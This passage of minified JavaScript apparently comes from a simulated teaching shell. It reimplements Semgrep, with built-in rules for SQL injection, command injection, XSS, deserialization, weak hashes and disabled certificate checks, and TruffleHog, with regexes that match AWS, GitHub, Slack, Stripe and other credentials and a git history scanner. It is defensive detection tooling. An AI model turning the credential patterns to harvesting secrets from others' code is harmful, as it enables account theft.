`)}N.forEach(r=>_.includes(r)&&Z(r));let re=new Map($.map(r=>[r.id,r])),G=new Set;for(let r of U){let l=xe(e,r.p);if(l===null)continue;let f=0,g=new Map;for(let z of $)for(let W of z.L){if(!Xn[W].test(r.p)&&!(r.given&&I.length===1))continue;let le=z.r.paths;if(le?.include&&!rn(le.include).map(an).some(ee=>ee(p(r.p)))||le?.exclude&&rn(le.exclude).map(an).some(ee=>ee(p(r.p)))||(G.add(z),re.get(z.id)!==z))continue;if(!g.has(W)){let ee;if(W==="regex"||W==="generic")ee={src:l,all:[],alias:new Map,root:null};else{let ie=rr(l,W);ie.junk&&(A+=ie.junk),ee=ir({...ie,src:l})}g.set(W,ee),w.has(r.p)||(w.add(r.p),j+=l.split(`
`).length)}let ve=g.get(W),k=new Set;for(let ee of ar(z.C,ve,W)){let ie=`${ee.s}:${ee.e}`;if(k.has(ie))continue;k.add(ie);let he=l.slice(0,ee.s).split(`
`),de=l.slice(0,ee.e).split(`
`),Ue=l.split(`
`);if(!s["disable-nosem"]&&[he.length-1,he.length-2].some((je,Ke)=>{let vt=/\bnosem(?:grep)?\b(?::\s*([\w.,: -]+))?/i.exec(Ue[je]??"");return vt&&(!Ke||/^\s*(#|\/\/|\/\*)/.test(Ue[je]))&&(!vt[1]||vt[1].split(/[, ]+/).some(bt=>bt&&(z.id===bt||z.id.endsWith("."+bt))))}))continue;let Ee=je=>String(je).replace(/\$[A-Z_][A-Z0-9_]*|\$\d+/g,Ke=>ee.env[Ke]?lr(ee.env[Ke],ve):Ke);b.push({s:z,f:r,l1:he.length,c1:he.at(-1).length+1,l2:de.length,c2:de.at(-1).length+1,o1:ee.s,o2:ee.e,msg:Ee(z.r.message).replace(/\s+$/,""),fix:z.r.fix!==void 0?Ee(z.r.fix):null,L:Ue}),f++}}(f||w.size%5===0)&&await e.wait(e.term?.erase?20:0)}b.sort((r,l)=>r.f.sh<l.f.sh?-1:r.f.sh>l.f.sh?1:r.o1-l.o1||r.o2-l.o2||(r.s.id<l.s.id?-1:1)),e.sh.note("semgrep",b.length),e.sh.note("semgrep.rules",[...new Set(b.map(r=>r.s.id))].join());let te=0;if(s.autofix){let r=new Map;for(let l of b)l.fix!==null&&(r.has(l.f.p)||r.set(l.f.p,[]),r.get(l.f.p).push(l));for(let[l,f]of r){let g=xe(e,l),z=1/0;for(let W of[...f].sort((le,ve)=>ve.o1-le.o1))W.o2>z||(g=g.slice(0,W.o1)+W.fix+g.slice(W.o2),z=W.o1);s.dryrun||(Ie(e,l,g),te++)}r.size&&!s.dryrun&&u(`Autofix successfully modified ${ls(te,"file")}.
`)}let L="";if(s.json)L=JSON.stringify({version:$i,results:b.map(r=>({check_id:r.s.id,path:r.f.sh,start:{line:r.l1,col:r.c1,offset:r.o1},end:{line:r.l2,col:r.c2,offset:r.o2},extra:{message:r.msg,...r.fix!==null?{fix:r.fix}:{},metadata:r.s.r.metadata??{},severity:r.s.r.severity,fingerprint:"requires login",lines:"requires login",validation_state:"NO_VALIDATOR",engine_kind:"OSS"}})),errors:N.map(r=>({code:2,level:"error",type:"Rule parse error",rule_id:r.id,message:r.fail.message})),paths:{scanned:U.filter(r=>w.has(r.p)).map(r=>r.sh)},engine_requested:"OSS",skipped_rules:[]})+`
`;else if(b.length){let r=Math.min(110,(e.term?.cols??120)-12),l=s["max-lines-per-finding"]??10;L=i(`${b.length} Code Finding${b.length===1?"":"s"}`).replace(/^/,"")+`        
`;let f=null;b.forEach((g,z)=>{let W=f?.f===g.f,le=W&&f.s===g.s&&f.msg===g.msg;if(W||(L+=`${z?`            
`:""}    ${o.b}${g.f.sh}${o.r}
`),!g.s.anon&&!le){let he=wi[g.s.r.severity];W&&f.s!==g.s&&(L+=`   
`),L+=`   ${he===3?o.bred+"❯❯❱":he===2?o.byel+" ❯❱":o.bgrn+"  ❱"}${o.r} ${o.b}${g.s.id}${o.r}
          ❰❰ Blocking ❱❱
${Ga(g.msg,Math.max(30,r-6)).map(de=>`          ${de}
`).join("")}${g.s.r.metadata?.shortlink?`          Details: ${g.s.r.metadata.shortlink}
`:""}          
`}g.fix!==null&&(L+=`           ▶▶┆ Autofix ▶ ${g.fix||"delete"}
`);let ve=g.L.slice(g.l1-1,g.l2),k=l&&ve.length>l?ve.length-l:0;k&&(ve=ve.slice(0,l));let ee=Math.min(...ve.filter(he=>he.trim()).map(he=>/^\s*/.exec(he)[0].length));L+=ve.map((he,de)=>{let Ue=Number.isFinite(ee)?ee:0,Ee=he.slice(Ue);if(o.b){let je=Math.max(de===0?g.c1-1:0,Ue),Ke=Math.max(g.l1+de===g.l2?g.c2-1:he.length,je);Ee=he.slice(Ue,je)+"\x1B[1m\x1B[24m"+he.slice(je,Ke)+o.r+he.slice(Ke)}return`${String(g.l1+de).padStart(13)}┆ ${Ee}
`}).join(""),k&&(L+=`             [hid ${k} additional lines, adjust with --max-lines-per-finding] 
`);let ie=b[z+1];ie&&ie.f===g.f&&ie.s===g.s&&(L+=`            ⋮┆----------------------------------------
`),f=g}),L+=`
`}s.output?Ie(e,s.output,L):e.out(L);let K=j?Math.max(0,100-A*100/j):null,d=[];F.inc.length&&d.push(`   ◦ Not matching --include patterns: ${F.inc.length}`),F.exc.length&&d.push(`   ◦ Matching --exclude patterns: ${F.exc.length}`),H.length&&d.push(`   ◦ Files matching .semgrepignore patterns: ${H.length}`);let T=G.size+N.filter(r=>_.includes(r)).length,a=ce&&U.some(r=>!r.given);if(s.verbose){let r=l=>l.length?[...l].sort().map(f=>`   • ${f}`).join(`
`):"   • <none>";u(`========================================
Files skipped:
========================================

  Always skipped by Semgrep:

   • <none>

  Skipped by .gitignore:
  (Disable by passing --no-git-ignore)

   • ${a?"<all files not listed by `git ls-files` were skipped>":"<none>"}

  Skipped by .semgrepignore:
  - https://semgrep.dev/docs/ignoring-files-folders-code/#understand-semgrep-defaults

${r(H)}

  Skipped by --include patterns:

${r(F.inc)}

  Skipped by --exclude patterns:

${r(F.exc)}

  Files that couldn't be accessed:

   • <none>

  Skipped by limiting to files smaller than 1000000 bytes:
  (Adjust with the --max-target-bytes flag)

   • <none>

  Partially analyzed due to parsing or internal Semgrep errors

   • <none>

`)}return u(`${i("Scan Summary")}Scan completed successfully.
 • Findings: ${b.length} (${b.length} blocking)
 • Rules run: ${T}
 • Targets scanned: ${w.size}
 • Parsed lines: ${K===null?"an unknown percentage":`~${K.toFixed(1)}%`}
${d.length?` • Scan skipped: 
${d.join(`
`)}
`:a?"":` • No ignore information available
`}${a?` • Scan was limited to files tracked by git
 • For a detailed list of skipped files and lines, run semgrep with the --verbose flag
`:""}Ran ${ls(T,"rule")} on ${ls(w.size,"file")}: ${ls(b.length,"finding")}.
`),N.length?2:s.error&&b.length?1:0}var vs=(e,t)=>`rules:
`+t.map(([s,n,o,u,i,h])=>`  - id: ${s}
    languages: [${e}]
    severity: ${n}
    message: >-
      ${o}
${u.replace(/^/gm,"    ")}
${h?`    fix: ${h}
`:""}    metadata:
      cwe: "${i}"
`).join(`
`),kt=e=>`pattern: ${/^[\w$.]+\(.*\)$/.test(e)&&!/[:#{]/.test(e)?e:`'${e.replace(/'/g,"''")}'`}`,qt=(...e)=>`pattern-either:
${e.map(t=>`  - ${kt(t)}`).join(`
`)}`,es=(e,t,s=[])=>`mode: taint
pattern-sources:
${e.map(n=>`  - ${kt(n)}`).join(`
`)}
pattern-sinks:
${t.map(n=>`  - ${kt(n)}`).join(`
`)}${s.length?`
pattern-sanitizers:
${s.map(n=>`  - ${kt(n)}`).join(`
`)}`:""}`,hs="CWE-89: SQL Injection",xs="CWE-78: OS Command Injection",jn="CWE-79: Cross-site Scripting",wo="CWE-95: Eval Injection",Ws="CWE-502: Deserialization of Untrusted Data",ln="CWE-328: Use of Weak Hash",bo="CWE-601: Open Redirect",Xa="CWE-22: Path Traversal",yi="CWE-295: Improper Certificate Validation",In="CWE-798: Use of Hard-coded Credentials",Si="CWE-1004: Sensitive Cookie Without HttpOnly",Ja="CWE-489: Active Debug Code",vi={"python.yaml":vs("python",[["python-sql-built-from-text","ERROR","The SQL statement is put together from text and $X. Pass values as parameters.",qt('$C.execute("..." + $X, ...)','$C.execute("..." % $X, ...)','$C.execute(f"...{$X}...", ...)','$C.execute("...".format(..., $X, ...), ...)'),hs],["flask-request-to-sql","ERROR","A value from the request reaches a SQL statement.",es(["request.$W.get(...)","request.$W[...]","request.get_json(...)"],["$C.execute($Q)"],["int(...)"]),hs],["subprocess-shell-true","ERROR","$F starts a shell. A visitor who controls a part of the command can add his own. Pass a list and leave shell=True out.",`patterns:
  - pattern: subprocess.$F(..., shell=True, ...)
  - pattern-not: subprocess.$F("...", ...)`,xs],["os-system","WARNING","os.system starts a shell with $X.",`patterns:
  - pattern: os.system($X)
  - pattern-not: os.system("...")`,xs],["eval-exec","ERROR","Text is run as a program.",`patterns:
  - pattern-either:
      - pattern: eval($X, ...)
      - pattern: exec($X, ...)
  - pattern-not: eval("...")
  - pattern-not: exec("...")`,wo],["pickle-load","ERROR","pickle runs code while it reads. Never use it for data from outside.",qt("pickle.loads(...)","pickle.load(...)"),Ws],["yaml-load","WARNING","yaml.load can build any object. Use yaml.safe_load.",`patterns:
  - pattern: yaml.load($X, ...)
  - pattern-not: yaml.load($X, Loader=yaml.SafeLoader)`,Ws],["template-from-text","ERROR","A template is made from a value. This can lead to template injection.",`patterns:
  - pattern: render_template_string($X, ...)
  - pattern-not: render_template_string("...", ...)`,"CWE-1336: Template Injection"],["python-weak-hash","WARNING","$H is not safe for passwords or signatures.",`patterns:
  - pattern: hashlib.$H(...)
  - metavariable-regex:
      metavariable: $H
      regex: ^(md5|sha1)$`,ln],["requests-no-verify","WARNING","The certificate of the server is not checked.",kt("requests.$M(..., verify=False, ...)"),yi],["flask-debug","WARNING","The debugger of Flask lets visitors run code.",kt("$APP.run(..., debug=True, ...)"),Ja],["flask-secret-key","WARNING","The key that signs the sessions stands in the source code.",qt('$APP.secret_key = "..."','$APP.config["SECRET_KEY"] = "..."'),In],["python-open-redirect","WARNING","The target of a redirect comes from the request.",es(["request.args.get(...)","request.form.get(...)","request.args[...]"],["redirect(...)"]),bo]]),"javascript.yaml":vs("javascript, typescript",[["js-sql-built-from-text","ERROR","The SQL statement is put together from text and $X. Pass values as parameters.",qt('$DB.query("..." + $X, ...)',"$DB.query(`...${$X}...`, ...)",'$DB.query("..." + $X + "...", ...)'),hs],["express-request-to-response","ERROR","A value from the request goes into the page without being escaped.",es(["req.query.$N","req.body.$N","req.params.$N"],["res.send(...)","res.write(...)"],["escape(...)","encodeURIComponent(...)"]),jn],["inner-html","WARNING","$V is written as HTML. Use textContent for text.",`patterns:
  - pattern-either:
      - pattern: $E.innerHTML = $V
      - pattern: $E.outerHTML = $V
      - pattern: document.write($V)
  - pattern-not: $E.innerHTML = "..."
  - pattern-not: $E.outerHTML = "..."
  - pattern-not: document.write("...")`,jn],["js-eval","ERROR","Text is run as a program.",`patterns:
  - pattern-either:
      - pattern: eval($X)
      - pattern: new Function(..., $X)
  - pattern-not: eval("...")`,wo],["child-process-exec","ERROR","exec starts a shell. Use execFile with a list.",`patterns:
  - pattern-either:
      - pattern: child_process.exec($X, ...)
      - pattern: exec($X, ...)
      - pattern: execSync($X, ...)
  - pattern-not: exec("...", ...)
  - pattern-not: execSync("...", ...)
  - pattern-not: child_process.exec("...", ...)`,xs],["jwt-key-in-code","WARNING","The key that signs the tokens stands in the source code.",qt('jwt.sign($P, "...", ...)','jwt.verify($P, "...", ...)'),In],["jwt-none","ERROR","Tokens without a signature are accepted.",qt('jwt.verify($T, $K, {..., algorithms: [..., "none", ...], ...})','jwt.sign($P, $K, {..., algorithm: "none", ...})'),"CWE-347: Improper Verification of Cryptographic Signature"],["js-cookie-without-httponly","WARNING","Scripts can read this cookie.",kt("$R.cookie($N, $V, {..., httpOnly: false, ...})"),Si],["js-open-redirect","WARNING","The target of a redirect comes from the request.",es(["req.query.$N","req.body.$N","req.params.$N"],["res.redirect(...)"]),bo],["message-without-origin","WARNING","The function does not look at the origin of a message.",`patterns:
  - pattern-either:
      - pattern: window.addEventListener("message", ($E) => { ... })
      - pattern: window.addEventListener("message", function ($E) { ... })
  - pattern-not: window.addEventListener("message", ($E) => { ... <... $E.origin ...> ... })`.replace(/\n  - pattern-not:.*$/,`
  - pattern-not-regex: \\.origin\\b`),"CWE-346: Origin Validation Error"],["math-random-token","INFO","Math.random can be guessed. Use crypto.randomBytes for secrets.",kt("Math.random().toString(...)"),"CWE-338: Weak Random Numbers"]]),"php.yaml":vs("php",[["php-request-to-sql","ERROR","A value from the request reaches a SQL statement. Use prepared statements.",es(["$_GET[...]","$_POST[...]","$_REQUEST[...]","$_COOKIE[...]"],["mysqli_query(...)","$DB->query(...)","$DB->exec(...)","pg_query(...)"],["intval(...)","(int) $X","mysqli_real_escape_string(...)","$DB->quote(...)"]),hs],["request-to-page","ERROR","A value from the request goes into the page without being escaped.",es(["$_GET[...]","$_POST[...]","$_REQUEST[...]","$_COOKIE[...]"],["echo ...;","print(...)"],["htmlspecialchars(...)","htmlentities(...)","intval(...)","strip_tags(...)"]),jn],["request-to-command","ERROR","A value from the request reaches a command.",es(["$_GET[...]","$_POST[...]","$_REQUEST[...]","$_COOKIE[...]"],["system(...)","exec(...)","shell_exec(...)","passthru(...)","popen(...)"],["escapeshellarg(...)","intval(...)"]),xs],["request-to-include","ERROR","A visitor can choose which file is included.",es(["$_GET[...]","$_POST[...]","$_REQUEST[...]","$_COOKIE[...]"],["include(...)","include_once(...)","require(...)","require_once(...)","file_get_contents(...)","readfile(...)"],["basename(...)"]),Xa],["unserialize","ERROR","unserialize can build any object. Use json_decode.",kt("unserialize(...)"),Ws],["php-eval","ERROR","Text is run as a program.",kt("eval($X)"),wo],["php-weak-hash","WARNING","Not safe for passwords. Use password_hash.",qt("md5(...)","sha1(...)"),ln],["loose-compare","WARNING","The operator == changes types before it compares. Use hash_equals for secrets, otherwise ===.",`patterns:
  - pattern-either:
      - pattern: $A == $_GET[...]
      - pattern: $A == $_POST[...]
      - pattern: $_GET[...] == $A
      - pattern: $_POST[...] == $A
      - pattern: md5(...) == $A`,"CWE-697: Incorrect Comparison"],["upload-name","WARNING","The file keeps the name that the visitor gave it.",kt('move_uploaded_file($_FILES[$F]["tmp_name"], <... $_FILES[$F]["name"] ...>)'),"CWE-434: Unrestricted Upload"],["php-open-redirect","WARNING","The target of a redirect comes from the request.",es(["$_GET[...]","$_POST[...]","$_REQUEST[...]"],["header(...)"]),bo]]),"java.yaml":vs("java",[["java-sql-built-from-text","ERROR","The SQL statement is put together from text and $X. Use a PreparedStatement.",qt('$S.executeQuery("..." + $X)','$S.executeQuery("..." + $X + "...")','$S.executeUpdate("..." + $X)','$S.executeUpdate("..." + $X + "...")','$S.execute("..." + $X)','$C.prepareStatement("..." + $X)'),hs],["java-request-to-sql","ERROR","A value from the request reaches a SQL statement.",es(["$R.getParameter(...)","$R.getHeader(...)"],["$S.executeQuery(...)","$S.executeUpdate(...)","$S.execute(...)"],["Integer.parseInt(...)","Long.parseLong(...)"]),hs],["runtime-exec","ERROR","A command is put together from text.",`patterns:
  - pattern: Runtime.getRuntime().exec($X, ...)
  - pattern-not: Runtime.getRuntime().exec("...", ...)`,xs],["object-input-stream","ERROR","readObject can build any object that the program knows.",kt("new ObjectInputStream(...).readObject()"),Ws],["read-object","WARNING","readObject can build any object that the program knows.",`patterns:
  - pattern: $X.readObject()
  - pattern-not: new ObjectInputStream(...).readObject()`,Ws],["java-weak-hash","WARNING","Not safe for passwords or signatures.",qt('MessageDigest.getInstance("MD5")','MessageDigest.getInstance("SHA-1")','MessageDigest.getInstance("SHA1")'),ln],["weak-cipher","WARNING","This cipher or mode is not safe.",`patterns:
  - pattern: Cipher.getInstance($A)
  - metavariable-regex:
      metavariable: $A
      regex: ^"?(DES|DESede|RC4|.*/ECB/)`,"CWE-327: Broken Cryptography"],["weak-random","INFO","java.util.Random can be guessed. Use SecureRandom for secrets.",kt("new java.util.Random(...)"),"CWE-338: Weak Random Numbers"],["java-cookie-without-httponly","WARNING","Scripts can read this cookie.",kt("$C.setHttpOnly(false)"),Si]]),"csharp.yaml":vs("csharp",[["csharp-sql-built-from-text","ERROR","The SQL statement is put together from text and $X. Use parameters.",qt('new SqlCommand("..." + $X, ...)','new SqlCommand("..." + $X + "...", ...)','new SqlCommand($"...{$X}...", ...)','$C.CommandText = "..." + $X;','$C.CommandText = "..." + $X + "...";'),hs],["binary-formatter","ERROR","BinaryFormatter can build any object.",kt("new BinaryFormatter()"),Ws],["process-start","WARNING","A program is started with text that is put together.",`patterns:
  - pattern: Process.Start($P, $A)
  - pattern-not: Process.Start("...", "...")`,xs],["csharp-weak-hash","WARNING","Not safe for passwords or signatures.",qt("MD5.Create()","SHA1.Create()"),ln]]),"go.yaml":vs("go",[["go-sql-built-from-text","ERROR","The SQL statement is put together from text. Use placeholders.",qt('$DB.Query("..." + $X, ...)','$DB.Exec("..." + $X, ...)','$DB.QueryRow("..." + $X, ...)',"$DB.Query(fmt.Sprintf(...), ...)","$DB.Exec(fmt.Sprintf(...), ...)"),hs],["shell-command","ERROR","A shell is started with text that is put together.",`patterns:
  - pattern: exec.Command($S, "-c", $X, ...)
  - pattern-not: exec.Command($S, "-c", "...", ...)`,xs],["tls-no-verify","WARNING","The certificate of the server is not checked.",kt("tls.Config{..., InsecureSkipVerify: true, ...}"),yi],["template-html","WARNING","$X goes into the page without being escaped.",`patterns:
  - pattern: template.HTML($X)
  - pattern-not: template.HTML("...")`,jn],["go-weak-hash","WARNING","Not safe for passwords or signatures.",qt("md5.New()","md5.Sum(...)","sha1.New()"),ln]]),"secrets.yaml":vs("regex",[["private-key","ERROR","A private key stands in the file.","pattern-regex: '-----BEGIN (RSA |EC |OPENSSH )?PRIVATE KEY-----'",In],["password-in-code","WARNING","A password stands in the source code.",`pattern-regex: '(?i)(password|passwd|secret|api_?key|token)["'']?\\s*[:=]\\s*["''][^"''\\s]{6,}["'']'`,In]])};var xi=/EXAMPLE|example\.(com|org)|XXXX|\*\*\*\*|changeme|placeholder/i,Ft="(?<![A-Za-z0-9_/+-])",Xt="(?![A-Za-z0-9_/+-])",yo=(e,t)=>new RegExp(`(?:${e})(?:.|[\\n\\r]){0,40}?${Ft}(${t})${Xt}`,"gi"),Ei=[["AWS",["AKIA","ASIA"],new RegExp(`${Ft}((?:AKIA|ASIA)[A-Z0-9]{16})${Xt}`,"g"),{extra:{Resource_type:"Access key"},pair:new RegExp(`${Ft}([A-Za-z0-9/+]{40})${Xt}`,"g")}],["Github",["ghp_","gho_","ghs_","ghu_","github_pat_"],new RegExp(`${Ft}((?:ghp|gho|ghu|ghs|ghr)_[A-Za-z0-9]{36,255}|github_pat_[A-Za-z0-9_]{82})${Xt}`,"g")],["Gitlab",["glpat-"],new RegExp(`${Ft}(glpat-[A-Za-z0-9_-]{20,22})${Xt}`,"g")],["Slack",["xoxb-","xoxp-","xoxa-","xapp-"],new RegExp(`${Ft}((?:xox[bpars]|xapp)-[0-9A-Za-z-]{20,150})${Xt}`,"g")],["SlackWebhook",["hooks.slack.com"],/(https:\/\/hooks\.slack\.com\/services\/T[A-Z0-9]+\/B[A-Z0-9]+\/[A-Za-z0-9]{20,})/g],["Stripe",["k_live"],new RegExp(`${Ft}([rs]k_live_[a-zA-Z0-9]{20,247})${Xt}`,"g")],["SendGrid",["SG."],new RegExp(`${Ft}(SG\\.[\\w-]{20,24}\\.[\\w-]{39,50})${Xt}`,"g")],["NpmToken",["npm_"],new RegExp(`${Ft}(npm_[A-Za-z0-9]{36})${Xt}`,"g")],["GoogleAPIKey",["AIza"],new RegExp(`${Ft}(AIza[0-9A-Za-z_-]{35})${Xt}`,"g")],["PrivateKey",["PRIVATE KEY"],/(-----BEGIN [A-Z ]*PRIVATE KEY-----[\s\S]{20,}?-----END [A-Z ]*PRIVATE KEY-----)/g],["JWT",["eyJ"],new RegExp(`${Ft}(eyJ[A-Za-z0-9_-]{8,}\\.eyJ[A-Za-z0-9_-]{8,}\\.[A-Za-z0-9_-]{16,})(?![A-Za-z0-9_-])`,"g")],["Postgres",["postgres"],/(postgres(?:ql)?:\/\/[^\s:@/"']+:[^\s@/"']+@[^\s"'<>]+)/g],["MongoDB",["mongodb"],/(mongodb(?:\+srv)?:\/\/[^\s:@/"']+:[^\s@/"']+@[^\s"'<>]+)/g],["Redis",["redis"],/(rediss?:\/\/[^\s:@/"']*:[^\s@/"']+@[^\s"'<>]+)/g],["URI",["http"],/(https?:\/\/[^\s:@/"'${}]{2,}:[^\s:@/"'${}]{3,}@[\w.-]+(?::\d+)?)/g],["FTP",["ftp://"],/(ftp:\/\/[^\s:@/"']+:[^\s@/"']+@[\w.-]+(?::\d+)?)/g],["Twilio",["twilio"],yo("twilio","[0-9a-f]{32}")],["Mailgun",["mailgun"],yo("mailgun","key-[a-z0-9]{32}")],["DigitalOceanV2",["dop_v1_"],new RegExp(`${Ft}(dop_v1_[a-f0-9]{64})${Xt}`,"g")],["Heroku",["heroku"],yo("heroku","[0-9A-F]{8}-[0-9A-F]{4}-[0-9A-F]{4}-[0-9A-F]{4}-[0-9A-F]{12}")]];function Va(e,t){let s=xe(e,t);if(s===null)throw new ye(`trufflehog: error: open ${t}: no such file or directory`,1);let n;try{n=Cs(s)}catch(o){throw new ye(`trufflehog: error: error parsing the provided configuration file: ${o.message}`,1)}return(n?.detectors??[]).map(o=>{let u=Object.entries(o.regex??{});if(!o.name||!u.length||!(o.keywords??[]).length)throw new ye(`trufflehog: error: custom detector "${o.name??""}" needs name, keywords and regex`,1);let i=at(String(u[0][1]),"g");if(!i)throw new ye(`trufflehog: error: invalid regex in custom detector "${o.name}": ${u[0][1]}`,1);return["CustomRegex",o.keywords.map(String),i,{name:o.name}]})}function So(e,t=Ei){let s=[],n=new Set,o=(u,i,h)=>{let q=u.toLowerCase();for(let[p,S,m,P]of t)if(S.some(O=>q.includes(O.toLowerCase())))for(let O of u.matchAll(m)){let y=O[1]??O[0];if(xi.test(y)||p==="AWS"&&![...u.slice(Math.max(0,O.index-500),O.index+520).matchAll(P.pair)].map(x=>x[1]).find(x=>/[a-z]/.test(x)&&/[A-Z]/.test(x)&&/\d/.test(x)&&!xi.test(x)))continue;let C=h??O.index+O[0].indexOf(y),N=`${p}:${y}:${h===void 0?C:i}`;n.has(N)||(n.add(N),s.push({type:p,raw:y,at:C,dec:i,extra:P?.extra,name:P?.name}))}};o(e,"PLAIN");for(let u of e.matchAll(new RegExp("(?<![A-Za-z0-9+/_-])[A-Za-z0-9+/]{24,}={0,2}","g"))){let i=pn(u[0]);i&&!/[\x00-\x08\x0e-\x1f\x7f-\xff]/.test(i)&&o(Nt(i),"BASE64",u.index)}return s.sort((u,i)=>u.at-i.at)}var Qa=`usage: TruffleHog [<flags>] <command> [<args> ...]

TruffleHog is a tool for finding credentials.

Flags:
  -h, --help                  Show context-sensitive help.
  -j, --json                  Output in JSON format.
      --only-verified         Only output verified results.
      --results=RESULTS       Which results to output: verified, unknown, unverified.
      --no-verification       Don't verify the results.
      --include-detectors="all"  Comma separated list of detector types to include.
      --exclude-detectors=EXCLUDE-DETECTORS
      --config=CONFIG         Path to a configuration file with your own detectors.
      --fail                  Exit with code 183 if results are found.
      --no-update             Don't check for updates.
      --version               Show application version.

Commands:
  git [<flags>] <uri>         Find credentials in git repositories.
      --since-commit=SINCE-COMMIT, --branch=BRANCH, --max-depth=MAX-DEPTH
      -i, --include-paths=FILE, -x, --exclude-paths=FILE
  filesystem [<flags>] [<path>...]
                              Find credentials in a filesystem.

Not simulated here: github, gitlab, docker, s3 and other sources, and the verification:
no provider is asked, so every result is unverified. For git, name a repository on this
computer: file:///home/learner/project
`;async function ki(e){let t=["github","gitlab","docker","s3","gcs","syslog","circleci","travisci","postman","jenkins","elasticsearch","huggingface","stdin","multi-scan","analyze","github-experimental"],s=e.args.find(x=>x[0]!=="-");if(t.includes(s))throw new ye(`trufflehog: error: the source ${s} is not simulated here`,1);let{o:n,rest:o}=lt(e.args,{"h|help":"bool","j|json":"bool","only-verified":"bool",results:"str","no-verification":"bool","include-detectors":"str","exclude-detectors":"str",config:"str",fail:"bool","no-update":"bool",version:"bool",concurrency:"int",debug:"bool",trace:"bool","since-commit":"str",branch:"str","max-depth":"int","i|include-paths":"str","x|exclude-paths":"str",directory:"many","log-level":"int","no-color":"bool",bare:"bool","print-avg-detector-time":"bool","filter-entropy":"float","filter-unverified":"bool","allow-verification-overlap":"bool","archive-max-size":"str"},{on:(x,U)=>new ye(x==="value"?`trufflehog: error: expected argument for flag '${U}', try --help`:`trufflehog: error: unknown ${U.startsWith("--")?"long":"short"} flag '${U}', try --help`,1)});if(n.version)return e.err(`trufflehog 3.90.5
`),0;let u=o.shift();if(n.help||!u)return e.err(Qa),n.help?0:1;if(!["git","filesystem"].includes(u))throw new ye(`trufflehog: error: expected command but got "${u}", try --help`,1);let i=[...n.config?Va(e,n.config):[],...Ei],h=x=>x.toLowerCase().split(",").map(U=>U.trim());if(n["include-detectors"]&&!/^all$/i.test(n["include-detectors"])){let x=h(n["include-detectors"]);i=i.filter(U=>x.includes(U[0].toLowerCase()))}if(n["exclude-detectors"]){let x=h(n["exclude-detectors"]);i=i.filter(U=>!x.includes(U[0].toLowerCase()))}let q=n["only-verified"]||n.results&&!h(n.results).includes("unverified"),p=e.sh.now(),S={chunks:0,bytes:0,n:0},m=(x,U,X)=>e.err(`${Ze("%Y-%m-%dT%H:%M:%SZ",e.sh.now())}	${x}	trufflehog	${U}${X?"	"+JSON.stringify(X):""}
`);n.json||e.err(`TruffleHog. Unearth your secrets.

`),m("info-0","running source",{source_manager_worker_id:"tQs3w",with_units:!0});let P=x=>{if(!x)return null;let U=xe(e,x);if(U===null)throw new ye(`trufflehog: error: unable to open ${x}`,1);return Pe(U).filter(X=>X.trim()&&X[0]!=="#").map(X=>at(X.trim())).filter(Boolean)},O=P(n["include-paths"]),y=P(n["exclude-paths"]),C=x=>(!O||O.some(U=>U.test(x)))&&!(y&&y.some(U=>U.test(x))),N=new Set,Z=[],_=(x,U,X)=>{let Y=`${x.type}${x.raw}${JSON.stringify(U)}`;if(N.has(Y)||(N.add(Y),S.n++,Z.push(x.type),q))return;let H=x.type==="PrivateKey"?x.raw.slice(0,64):x.type==="AWS"?x.raw:"";if(n.json){e.out(JSON.stringify({SourceMetadata:{Data:X==="git"?{Git:{commit:U.Commit,file:U.File,email:U.Email,repository:U.Repository,timestamp:U.Timestamp,line:U.Line}}:{Filesystem:{file:U.File,line:U.Line}}},SourceID:1,SourceType:X==="git"?16:15,SourceName:`trufflehog - ${X}`,DetectorName:x.type,DecoderName:x.dec,Verified:!1,VerificationFromCache:!1,Raw:x.raw,RawV2:"",Redacted:H,ExtraData:x.extra?{resource_type:"Access key"}:x.name?{name:x.name}:null,StructuredData:null})+`
`);return}let F=e.tty?"\x1B[33m":"",V=e.tty?"\x1B[0m":"";e.out(`${F}Found unverified result
Detector Type: ${x.type}
Decoder Type: ${x.dec}
Raw result: ${V}${x.raw}${F}
${x.extra?Object.entries(x.extra).map(([ne,J])=>`${ne}: ${J}
`).join(""):""}${x.name?`Name: ${x.name}
`:""}${Object.entries(U).map(([ne,J])=>`${ne}: ${J}
`).join("")}${V}
`)};if(u==="filesystem"){let x=[...o,...n.directory??[]];if(!x.length)throw new ye("trufflehog: error: no path given. Example: trufflehog filesystem .",1);let U=(X,Y)=>{let H=e.vfs.tryGet(X,{who:e.who});if(!H){m("error","encountered errors during scan",{errors:[`lstat ${Y}: no such file or directory`]});return}if(H.t==="d"){for(let V of[...H.c.keys()].sort())U(X==="/"?"/"+V:`${X}/${V}`,Y==="/"?"/"+V:`${Y}/${V}`);return}if(H.t!=="f"||H.bin||!C(Y))return;let F=xe(e,X);if(F){S.chunks+=Math.ceil(F.length/10240),S.bytes+=F.length;for(let V of So(F,i))_(V,{File:Y,Line:F.slice(0,V.at).split(`
`).length},"filesystem")}};for(let X of x)U(e.abs(X),X.replace(/(.)\/$/,"$1"))}else{let x=o[0];if(!x)throw new ye("trufflehog: error: required argument 'uri' not provided, try --help",1);if(/^(https?|ssh):|^git@/.test(x))throw new ye("trufflehog: error: an address on the network is not simulated here. Clone it first, then name the folder: file:///home/learner/project",1);let U=e.abs(x.replace(/^file:\/\//,"")||"."),X=e.vfs.tryGet(U+"/.git/HEAD")?U+"/.git":e.vfs.tryGet(U+"/HEAD")&&e.vfs.tryGet(U+"/objects")?U:null;if(!X)return m("error","error running scan",{error:`failed to scan Git: could not clone Git repository: fatal: '${U}' does not appear to be a git repository`}),1;let Y=new bs({vfs:e.vfs,who:e.who,gd:X,wt:null}),H;if(n.branch){let J=Y.rev(n.branch);if(!J)return m("error","error running scan",{error:`unable to resolve ref ${n.branch}`}),1;H=[J]}else H=[...new Set([...Y.refs("refs/").values(),Y.head()].filter(Boolean).map(J=>{try{return Y.peel(J)}catch{return null}}).filter(Boolean))];let F=[];if(n["since-commit"]){let J=Y.rev(n["since-commit"]);if(!J)return m("error","error running scan",{error:`unable to resolve commit ${n["since-commit"]}`}),1;F.push(J)}let V;try{V=Y.walk(H,{not:F}).map(J=>J.id??J)}catch{V=[]}n["max-depth"]&&(V=V.slice(0,n["max-depth"]));let ne=0;for(let J of V){let ce,Q,c;try{if(ce=Y.commit(J),ce.parents.length>1)continue;Q=ce.parents[0]&&Y.has(ce.parents[0])?mr(Y,ce.parents[0]):new Map,c=Y.files(ce.tree)}catch{continue}++ne%20===0&&await e.wait(0);let v=(I,b)=>({Commit:J,Email:`${ce.author.name} <${ce.author.email}>`,File:I,Line:b,Repository:`file://${U}`,Timestamp:Ze("%Y-%m-%d %H:%M:%S 